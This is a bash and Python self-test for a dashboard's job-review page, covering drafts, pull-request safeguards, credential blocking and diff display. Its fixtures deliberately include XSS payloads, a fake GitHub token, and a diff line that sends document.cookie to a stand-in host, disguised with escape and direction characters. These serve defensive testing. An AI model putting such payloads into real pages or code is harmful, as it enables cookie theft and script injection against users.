#!/bin/bash
# The Work page of the dashboard (assets/work.js, the default): a request becomes a draft, a draft becomes a job, a question is answered, a limit is raised.
# A real dashboard on a free port in a throwaway Quarterdeck, the fake model, a real git repository, no network and no real model.
#   1  GET /api/jobs and POST /api/ticket/start: the shapes and the refusals; the draft is kept when the job cannot start
#      GET /api/job and POST /api/job/action (the Decide view): the change, the checks, a pull request pushed at the commit shown, a branch thrown away
#   2  with QUARTERDECK_UI=classic nothing of it is served
#   3  the page in a headless browser, at 1280 and 390 pixels, by keyboard and in Demo mode (skipped, saying so, when this machine has none)
# QD_KEEP_SHOTS=<folder> copies the pictures there.
ST_PROVIDER=fake
source "$(dirname "${BASH_SOURCE[0]}")/selftest-lib.sh"
st_init planner purser panel shipwright surveyor inspector
cp -R "$REAL"/bin/. "$T/bin/"; rm -rf "$T/bin/__pycache__" "$T/bin/integrations/__pycache__"
cp -R "$REAL/dashboard" "$T/dashboard"; cp -R "$REAL/packs" "$T/packs"
mkdir -p "$T/home" "$T/shots" "$T/state/cycles" && export HOME="$T/home" XDG_CONFIG_HOME="$T/home/.config" QUARTERDECK_HOME="$T" T REAL; touch "$T/.quarterdeck-home"
DASH=""; trap '[ -z "$DASH" ] || kill "$DASH" 2>/dev/null; [ -n "${QD_KEEP:-}" ] || rm -rf "$T"' EXIT
for n in shop quiet hub; do git init -q -b main "$T/$n"; printf 'def reset(n):\n    return n\n' > "$T/$n/app.py"; git -C "$T/$n" add -A; git -C "$T/$n" commit -q -m init; done
jq -n --arg t "$T" 'def p($n; $c; $d): {repo:"", path:($t + "/" + $n), default_branch:"main", duties:$d, guardrails:[], verify:"python3 -m py_compile app.py"} + {cycle:$c};
  {shop: p("shop"; true; ["planner","purser","panel","shipwright"]), quiet: p("quiet"; false; ["planner"]), hub: (p("hub"; false; ["shipwright"]) + {repo:"demo/hub"})}' > "$T/config/projects.json"
git init -q --bare "$T/hub.git"; git -C "$T/hub" remote add origin "$T/hub.git"; git -C "$T/hub" push -q origin main; git -C "$T/hub" fetch -q
branch() { # branch <n> <a line of the change> -> a finished build on ticket/<n>-x, as the shipwright leaves it
  git -C "$T/hub" checkout -q -b "ticket/$1-x" main; printf '%s\n' "$2" >> "$T/hub/app.py"; git -C "$T/hub" commit -qam "build: job $1"; git -C "$T/hub" checkout -q main; }
branch 1 'x = "<img src=x onerror=window.hacked=1>"'; branch 2 'y = 2'; branch 3 "k = 'ghp_$(printf 'a1B2c3D4e5F6%.0s' 1 2 3)'"
git -C "$T/hub" checkout -q -b ticket/10-x main; printf 'z = 10\n' >> "$T/hub/app.py"; GIT_AUTHOR_EMAIL=quarterdeck@localhost git -C "$T/hub" commit -qam 'build: job 10'; git -C "$T/hub" checkout -q main
cat > "$T/gh" <<'G'
#!/bin/bash
printf '%s\n' "$*" >> "$T/gh-calls"
case "$1 $2" in
  "pr create") echo "https://github.com/demo/hub/pull/7" ;;
  "pr view") printf '{"number":7,"state":"OPEN","isDraft":false,"mergeable":"MERGEABLE","headRefOid":"%s","baseRefName":"main","statusCheckRollup":[{"conclusion":"SUCCESS"},{"state":"PENDING"}]}' "$(git -C "$T/hub.git" rev-parse ticket/1-x)" ;;
  "pr diff") git -C "$T/hub" diff main...ticket/1-x ;;
esac
G
chmod +x "$T/gh"; export QUARTERDECK_GH="$T/gh"
export QUARTERDECK_FAKE_SCRIPT="$T/fake-script.json" QUARTERDECK_DAILY_BUDGET=100 QUARTERDECK_CALL_BUDGET=0.01 QUARTERDECK_CYCLE_BUDGET=15
cat > "$QUARTERDECK_FAKE_SCRIPT" <<'J'
[{"text": "TICKETS_JSON: {\"tickets\":[{\"title\":\"Add a reset button\",\"body\":\"It sets the counter to zero. <b>bold</b>\",\"acceptance\":[\"Press Reset and the counter shows 0\"]},{\"title\":\"Say when it was reset\",\"body\":\"A line under the button.\",\"acceptance\":[\"Press Reset and the time shows\"]}]}\nRESULT: DRAFTED 2 tickets"}]
J
python3 - <<'P'
import json, os, subprocess
T = os.environ["T"]
for n in (1, 2, 3):
    head = subprocess.run(["git", "-C", T + "/hub", "rev-parse", f"ticket/{n}-x"], capture_output=True, text=True).stdout.strip()
    json.dump({"kind": "cycle", "id": f"cyc-hub-t{n}-1", "project": "hub", "ticket": n, "title": f"Hub job {n}", "apply": True, "status": "awaiting-review", "started": "2026-01-05T08:00:00Z", "cost": 1.5,
               "budget": {"ceiling": 15}, "stages": [], "final": "", "pr": None, "branch": f"ticket/{n}-x", "head": head, "review": f"git -C {T}/hub diff origin/main...ticket/{n}-x",
               "checks": [{"name": "verify", "cmd": "npm test", "before": 1, "after": 0}, {"name": "lint", "cmd": "npm run lint", "before": 0, "after": 127}],
               "findings": [{"severity": "minor", "file": "app.py", "line": 3, "title": "A <i>name</i>", "body": "why"}]}, open(f"{T}/state/cycles/cyc-hub-t{n}-1.json", "w"))
head10 = subprocess.run(["git", "-C", T + "/hub", "rev-parse", "ticket/10-x"], capture_output=True, text=True).stdout.strip()
json.dump({"kind": "cycle", "id": "cyc-hub-t10-1", "project": "hub", "ticket": 10, "title": "Hub job 10", "apply": True, "status": "awaiting-review", "started": "2026-01-05T08:00:00Z", "cost": 1.5,
           "budget": {"ceiling": 15}, "stages": [], "final": "", "pr": None, "branch": "ticket/10-x", "head": head10, "review": f"git -C {T}/hub diff origin/main...ticket/10-x",
           "checks": [], "findings": []}, open(f"{T}/state/cycles/cyc-hub-t10-1.json", "w"))
def rec(n, status, **k):
    r = {"kind": "cycle", "id": f"cyc-shop-t{n}-1", "project": "shop", "issue": None, "ticket": n, "title": f"Job number {n}", "apply": True, "status": status, "started": "2026-01-05T08:00:00Z",
         "cost": 2.5, "budget": {"ceiling": 15}, "stages": [], "final": "", "pr": None, **k}
    json.dump(r, open(f"{T}/state/cycles/{r['id']}.json", "w"))
rec(91, "needs-human", question={"stage": "Shipwright", "text": "Which colour? <script>window.hacked=1</script>"})
rec(93, "needs-human", question={"stage": "plan", "text": "The plan is ready and nothing is built yet. 1. One", "plan": [{"title": "Step <i>one</i>", "do": "Add the button"}]})
rec(92, "stopped-ceiling", cost=15.2, final="stopped at the cycle ceiling: the next step did not fit.")
P
up() { # up <the setting>
  [ -z "$DASH" ] || { kill "$DASH" 2>/dev/null; wait "$DASH" 2>/dev/null; }
  PORT=$(python3 -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1",0)); print(s.getsockname()[1]); s.close()'); export QD_PORT="$PORT"
  ${1:+env QUARTERDECK_UI="$1"} env QUARTERDECK_DASHBOARD_PORT="$PORT" python3 "$T/bin/dashboard.py" > "$T/dash.log" 2>&1 & DASH=$!
  st_http_up "http://127.0.0.1:$PORT/api/health" || { echo "  FAIL  the dashboard did not start: $(tail -3 "$T/dash.log" | tr '\n' ' ')"; exit 1; }
}
up classic
ck "with the classic setting the page does not carry the Work page" '! curl -s "http://127.0.0.1:$PORT/" | grep '"'"'src=./assets/work.js'"'"' >/dev/null'
unset QUARTERDECK_UI; up
ck "with no setting, it does" 'curl -s "http://127.0.0.1:$PORT/" | grep '"'"'src=./assets/work.js'"'"' >/dev/null'
ck "the setting works from your own config file, with quotes and without" 'cd "$T/bin" && for v in "=simple" "=\"simple\"" "=simple   # on"; do mkdir -p "$T/cfg/config"; echo "QUARTERDECK_UI$v" > "$T/cfg/config/quarterdeck.env"; [ "$(env -u QUARTERDECK_UI python3 -c "import projectroots as p, pathlib; print(p.env_flag(\"QUARTERDECK_UI\", \"\", (pathlib.Path(\"$T/cfg\"),)))")" = simple ] || break; v=ok; done; [ "$v" = ok ]'
ck "an unpaired reader gets nothing from /api/jobs" '[ "$(curl -s -o /dev/null -w "%{http_code}" "http://127.0.0.1:$PORT/api/jobs")" = 401 ]'

( cd "$T/bin" && python3 - <<'P'
import json, os, sys
sys.path.insert(0, ".")
import dashboard as d, tickets as tk, work as w
bad = 0
def chk(label, cond):
    global bad; bad += not cond; print(("  ok    " if cond else "  FAIL  ") + label)
j = d.jobs_view()
chk("the jobs are the terminal's rows, and only a project that allows jobs is on", [x["id"] for x in j["jobs"]] and {x["id"] for x in j["jobs"]} == {x["id"] for x in w.rows()} and {p["name"]: p["on"] for p in j["projects"]} == {"shop": True, "quiet": False, "hub": False})
T1 = {"title": "One", "body": "b", "acceptance": ["the old check"]}
did = tk.draft_save("shop", "ask", [T1])["id"]
b = {"project": "shop", "draft": did, "size": "quick", "checks": ["a new check"], "confirm": True}
chk("a start without confirm, with another size, with checks that are no list, or on a project that is off, is refused and the draft stays",
    [d.ticket_start_api({**b, **x})[0] for x in ({"confirm": 1}, {"size": "huge"}, {"checks": "x"}, {"project": "quiet"}, {"checks": [" "]})] == [400] * 5 and [x["id"] for x in tk.drafts("shop")] == [did])
real, got = d.start_cycle, []
def refuse(*a): raise ValueError("no")
d.start_cycle = refuse
code = d.ticket_start_api(b)[0]
chk("a job that cannot start leaves the draft, so what was paid for is not lost", code == 400 and [x["id"] for x in tk.drafts("shop")] == [did])
d.start_cycle = lambda *a: got.append(a) or {"id": "cyc-x"}
code = d.ticket_start_api({**b, "checks": ["the last check"]})[0]
t = [x for x in tk.load("shop")["tickets"] if x["title"] == "One"]
chk("trying again starts it once, in the size asked, with the checks shown last, and then the draft is gone",
    code == 200 and len(t) == 1 and t[0]["acceptance"] == ["the last check"] and got == [("shop", None, True, t[0]["id"], "quick")] and not tk.drafts("shop"))
d.start_cycle = real
class G(d.Handler):
    path, got = "/api/state", None
    def __init__(self): pass
    _local_host = _read_ok = lambda self: True
    def _send(self, code, *a, **k): self.got = code
real, d.build_state = d.build_state, lambda: d.demo_set(True) or d.no_demo("read it")
g = G(); g.do_GET(); d.build_state = real; d.demo_set(False)
chk("a page that was loading when Demo is switched on gets Demo's answer, not a dropped request", g.got == 200)
# ---- the built-in add-ons
import addons as ad, pathlib, tempfile
import integrations.loop as il
t = pathlib.Path(tempfile.mkdtemp()); (t / "state").mkdir()
new = ad.switches(t); (t / "state" / "dashboard.pid").write_text("1"); old = ad.switches(t)
chk("the built-in add-ons are off in a new data folder and on where a dashboard ran before", not any(new.values()) and all(old.values()) and set(new) == {"brain", "helm", "social"})
ad.switch(t, "helm", False); chk("  a switch is kept, and the others stay as they were", ad.switches(t) == {"brain": True, "helm": False, "social": True})
d.start_addon_loops(); chk("  off, their loops do not start and nothing is collected", not d._ADDON_LOOPS and not d.attention_on())
ran = []; il.OFF = lambda: d.SOCIAL
il.run_due({"sources": {n: {"enabled": True} for n in ("gmail", "linkedin", "x")}}, {}, 1e9, ran.append); chk("  and no social feed is read", ran == ["gmail"])
chk("  a name that is not one, or an answer that is not yes or no, is refused", [d.addons_api(b)[0] for b in ({"id": "nope", "on": True}, {"id": "helm", "on": 1}, {})] == [400] * 3)
# ---- the Decide view
import subprocess
hub = lambda *a: subprocess.run(["git", "-C", os.environ["T"] + "/hub", *a], capture_output=True, text=True).stdout.strip()
remote = lambda: subprocess.run(["git", "-C", os.environ["T"] + "/hub.git", "branch", "--format=%(refname:short)"], capture_output=True, text=True).stdout.split()
j = d.job_view("cyc-hub-t1-1")
chk("a finished job shows its change by file, its checks before and after in words, and its findings",
    [(f["path"], f["add"], f["del"]) for f in j["files"]] == [("app.py", 1, 0)] and [(c["before"], c["after"]) for c in j["checks"]] == [("failed (exit 1)", "passed"), ("passed", "command not found")] and j["findings"][0]["line"] == "3" and j["can_open_pr"])
chk("  a line that looks like a credential is not shown", "ghp_a1" not in json.dumps(d.job_view("cyc-hub-t3-1")))
chk("  a job that is not there, and an id that is a path, are nothing", d.job_view("cyc-nope") is None and d.job_view("../projects") is None)
act = lambda n, action, head=None, confirm=True: d.job_action_api({"id": f"cyc-hub-t{n}-1", "action": action, "head": head, "confirm": confirm})
code, got = act(3, "pr", hub("rev-parse", "ticket/3-x"))
chk("a change that holds a credential does not leave", code == 409 and "credential" in got["error"] and remote() == ["main"])
chk("a pull request needs a yes and the commit that was shown", act(1, "pr", j["head"], False)[0] == 400 and act(1, "pr", hub("rev-parse", "main"))[0] == 409 and remote() == ["main"])
code10, got10 = act(10, "pr", hub("rev-parse", "ticket/10-x"))
ghc = os.environ["T"] + "/gh-calls"
chk("a branch with a quarterdeck@localhost commit is refused before push",
    code10 == 409 and all(w in got10["error"] for w in ("quarterdeck@localhost", "user.name", "user.email")) and "ticket/10-x" not in remote() and (not os.path.exists(ghc) or not any("pr create" in ln and "ticket/10-x" in ln for ln in open(ghc))))
f = d.CYCLES / "cyc-hub-t2-1.json"; r = d.read_json(f, {})
d.write_json(f, {**r, "branch": "main"})
chk("  and the default branch is never pushed", act(2, "pr", hub("rev-parse", "main"))[0] == 409 and not os.path.exists(os.environ["T"] + "/gh-calls"))
d.write_json(f, r)
hub("branch", "-f", "ticket/2-x", "ticket/1-x")
chk("a branch that is not what the crew built is said to have moved, and is not thrown away", d.job_view("cyc-hub-t2-1")["moved"] and act(2, "discard")[0] == 409 and hub("rev-parse", "ticket/2-x") == j["head"])
hub("branch", "-f", "ticket/2-x", r["head"])
code, got = act(2, "discard")
chk("one that is goes, with the command that brings it back", code == 200 and r["head"][:12] in got["undo"] and hub("branch", "--list", "ticket/2-x") == "" and "cyc-hub-t2-1" not in [x["id"] for x in w.rows()])
n = tk.local_add("shop", [{"title": "Plan I do not like", "body": "b", "acceptance": ["c"]}])[0]["id"]; tk.update("shop", n, status="building")
d.write_json(d.CYCLES / f"cyc-shop-t{n}-9.json", {**d.read_json(d.CYCLES / "cyc-shop-t93-1.json", {}), "id": f"cyc-shop-t{n}-9", "ticket": n})
d.mission_action({"id": f"cycle:cyc-shop-t{n}-9", "action": "dismiss"})
chk("a job that waits for an answer can be put away, and its ticket can be started again", f"cyc-shop-t{n}-9" not in [x["id"] for x in w.rows()] and tk.get("shop", n)["status"] == "open")
tk.update("shop", n, status="done"); (d.CYCLES / f"cyc-shop-t{n}-9.json").unlink()
hist = lambda: {x["id"]: x["outcome"] for x in w.history()}
chk("  and is in the history as discarded, while what waits for you is not in it", hist() == {"cyc-hub-t2-1": "Discarded"})
d.write_json(d.CYCLES / "cyc-hub-t3-1.json", {**d.read_json(d.CYCLES / "cyc-hub-t3-1.json", {}), "status": "stopped"}); d.mission_action({"id": "cycle:cyc-hub-t3-1", "action": "dismiss"}); hub("branch", "-f", "ticket/4-x", "main")
d.write_json(d.CYCLES / "cyc-hub-t4-1.json", {**r, "id": "cyc-hub-t4-1", "ticket": 4, "branch": "ticket/4-x"})
d.write_json(d.CYCLES / "cyc-hub-t5-1.json", {**r, "id": "cyc-hub-t5-1", "ticket": 5, "branch": "ticket/5-x"})
d.write_json(d.CYCLES / "cyc-hub-t6-1.json", {**r, "id": "cyc-hub-t6-1", "ticket": 6, "status": "nothing", "branch": None})
chk("  each other end has its own word", hist() == {"cyc-hub-t2-1": "Discarded", "cyc-hub-t3-1": "Put away", "cyc-hub-t4-1": "Merged", "cyc-hub-t5-1": "Branch removed", "cyc-hub-t6-1": "Nothing needed changing"})
gone = d.job_view("cyc-hub-t5-1")
chk("a job whose branch is gone says so, and offers no pull request and no merge command", "gone" in gone["why"] and not gone["can_open_pr"] and not gone["no_repo"] and gone["merge"] == "" and j["merge"])
chk("a job lists its steps with what each said and cost, and not the ones that were skipped",
    w.row({**r, "stages": [{"title": "Shipwright", "state": "done", "verdict": "BRANCH", "cost": 1.234}, {"title": "Caulker", "state": "skipped"}, {"title": "Surveyor", "state": "running"}]})["steps"]
    == [{"title": "Shipwright", "state": "done", "says": "BRANCH", "cost": 1.23}, {"title": "Surveyor", "state": "running", "says": "running", "cost": 0.0}])
chk("a job that built nothing says that first", w.card({"status": "needs-human", "final": "no local branch: the shipwright said REFUSED: the branch holds a build"})["body"] == "Nothing was built: the shipwright said REFUSED: the branch holds a build")
asked, real_git = [], w._git_says
w._git_says = lambda *a: (asked.append(a), real_git(*a))[1]
rec5 = d.read_json(d.CYCLES / "cyc-hub-t5-1.json", {}); w._git_said.clear(); w.GIT_TTL = 60.0; first = (w.settled(rec5), w.settled(rec5)); w.GIT_TTL = 0.0; w.settled(rec5); w._git_says = real_git
chk("what git said of a branch is used again only for as long as the dashboard allows, and never by default", first == ("Branch removed", "Branch removed") and len(asked) == 2)
was = {"id": "cyc-x-1", "project": "hub", "title": "t", "status": "awaiting-review", "branch": "ticket/1-x", "head": "abc", "started": "2026-01-01T00:00:00Z"}
open_, done = w.decide(was, "", "abc", repo="o/r"), w.decide(was, "", "abc", repo="o/r", outcome="Merged")
chk("a job that was decided already is shown with how it ended, and offers no merge, pull request or discard",
    "remove" in open_["actions"] and open_["can_open_pr"] and open_["merge"] and open_["outcome"] == ""
    and done["outcome"] == "Merged" and done["says"] == "Merged" and done["group"] == "done" and done["actions"] == [] and not done["can_open_pr"] and done["merge"] == "" and not done["no_repo"])
hid = "diff --git a/a.js b/a.js\n--- a/a.js\n+++ b/a.js\n@@ -1,2 +1,5 @@\n const a = 1;\n+// note \x1b]\n+fetch('https://example.invalid/?' + document.cookie);\n+run('x');\r\n+\u202eback\n"
got = w.files(hid)[0][0]
chk("a diff shows every line it holds: an escape or a direction character in a file is written out, and hides nothing after it",
    got["add"] == 4 and "fetch('https://example.invalid/" in got["patch"] and "run('x');" in got["patch"] and "<U+001B>]" in got["patch"] and "<U+202E>back" in got["patch"] and "\x1b" not in got["patch"] and "\r" not in got["patch"] and "<U+000D>" not in got["patch"])
sys.exit(bool(bad))
P
) || fails=$((fails + 1))

if node "$REAL/bin/work-page.mjs" probe >/dev/null 2>&1; then
  LINK=$(QUARTERDECK_DASHBOARD_PORT="$PORT" python3 "$T/bin/dashboard.py" link)
  OUT=$(QD_LINK="$LINK" QD_SHOTS="$T/shots" QD_T="$T" node "$REAL/bin/work-page.mjs" 2>&1); RC=$?
  printf '%s\n' "$OUT" | sed -n -e 's/^ok /  ok    /p' -e 's/^FAIL /  FAIL  /p'
  nf=$(printf '%s\n' "$OUT" | grep -c '^FAIL '); fails=$((fails + nf))
  if [ "$RC" != 0 ] && [ "$nf" = 0 ]; then printf '  FAIL  the page test crashed: %s\n' "$(printf '%s\n' "$OUT" | tail -3 | tr '\n' ' ')"; fails=$((fails + 1)); fi
  ck "names, headings, contrast and labels pass the accessibility check, in both themes" 'env -u QUARTERDECK_DASHBOARD_PORT QUARTERDECK_UI=simple node "$REAL/bin/a11y-check.mjs" --views work,history,settings 2>&1 | tail -1 | jq -e ".views == 12 and .issues == 0"'
  [ -z "${QD_KEEP_SHOTS:-}" ] || cp -R "$T/shots/." "$QD_KEEP_SHOTS"
else
  st_skip_browser "the Work page itself is not run"
fi
st_done
